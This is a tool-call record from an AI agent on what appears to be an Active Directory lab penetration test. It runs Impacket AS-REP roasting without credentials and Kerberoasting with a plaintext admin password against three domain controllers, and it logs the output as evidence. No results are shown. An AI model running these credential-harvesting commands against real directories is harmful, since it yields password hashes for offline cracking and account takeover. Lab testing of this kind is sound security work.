# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~30s, 直接调用 0.10.0 CLI 抓 3 域 AS-REP 真实输出","directly_call_identifier":"try_getnpusers_3dc_real","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"mkdir -p /home/djx/yakit-projects/aispace/1942_session_20261211_7afb8/task_1-10_domain_dominance/evidence \u0026\u0026 cd /home/djx/yakit-projects/aispace/1942_session_20261211_7afb8/task_1-10_domain_dominance/evidence \u0026\u0026 echo '=== Test 1: AS-REP Roasting sevenkingdoms.local 免认证 ===' \u003e evidence_1_10_asrep_kerb_attempt.log 2\u003e\u00261; /home/djx/.local/bin/GetNPUsers.py -dc-ip 192.168.56.10 -no-pass -usersfile /tmp/users_test.txt sevenkingdoms.local/ 2\u003e\u00261 | tee -a evidence_1_10_asrep_kerb_attempt.log; echo; echo '=== Test 2: AS-REP Roasting north.sevenkingdoms.local ===' | tee -a evidence_1_10_asrep_kerb_attempt.log; /home/djx/.local/bin/GetNPUsers.py -dc-ip 192.168.56.11 -no-pass -usersfile /tmp/users_test.txt north.sevenkingdoms.local/ 2\u003e\u00261 | tee -a evidence_1_10_asrep_kerb_attempt.log; echo; echo '=== Test 3: AS-REP Roasting essos.local ===' | tee -a evidence_1_10_asrep_kerb_attempt.log; /home/djx/.local/bin/GetNPUsers.py -dc-ip 192.168.56.12 -no-pass -usersfile /tmp/users_test.txt essos.local/ 2\u003e\u00261 | tee -a evidence_1_10_asrep_kerb_attempt.log; echo; echo '=== Test 4: Kerberoast sevenkingdoms.local with admin:Password123 ===' | tee -a evidence_1_10_asrep_kerb_attempt.log; /home/djx/.local/bin/GetUserSPNs.py -dc-ip 192.168.56.10 -request sevenkingdoms.local/admin:Password123 2\u003e\u00261 | tee -a evidence_1_10_asrep_kerb_attempt.log; echo; echo '=== Test 5: Kerberoast north.sevenkingdoms.local ===' | tee -a evidence_1_10_asrep_kerb_attempt.log; /home/djx/.local/bin/GetUserSPNs.py -dc-ip 192.168.56.11 -request north.sevenkingdoms.local/admin:Password123 2\u003e\u00261 | tee -a evidence_1_10_asrep_kerb_attempt.log; echo; echo '=== Test 6: Kerberoast essos.local ===' | tee -a evidence_1_10_asrep_kerb_attempt.log; /home/djx/.local/bin/GetUserSPNs.py -dc-ip 192.168.56.12 -request essos.local/admin:Password123 2\u003e\u00261 | tee -a evidence_1_10_asrep_kerb_attempt.log","timeout":60}}
```

